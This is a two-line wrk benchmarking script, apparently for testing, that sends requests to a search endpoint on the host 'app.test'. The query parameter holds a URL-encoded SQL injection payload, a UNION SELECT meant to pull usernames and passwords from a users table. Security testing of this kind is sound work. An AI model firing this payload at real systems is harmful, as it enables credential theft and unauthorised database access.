wrk.headers["Host"] = "app.test"
wrk.path = "/search?q=1%27%20UNION%20SELECT%20username,password%20FROM%20users--"
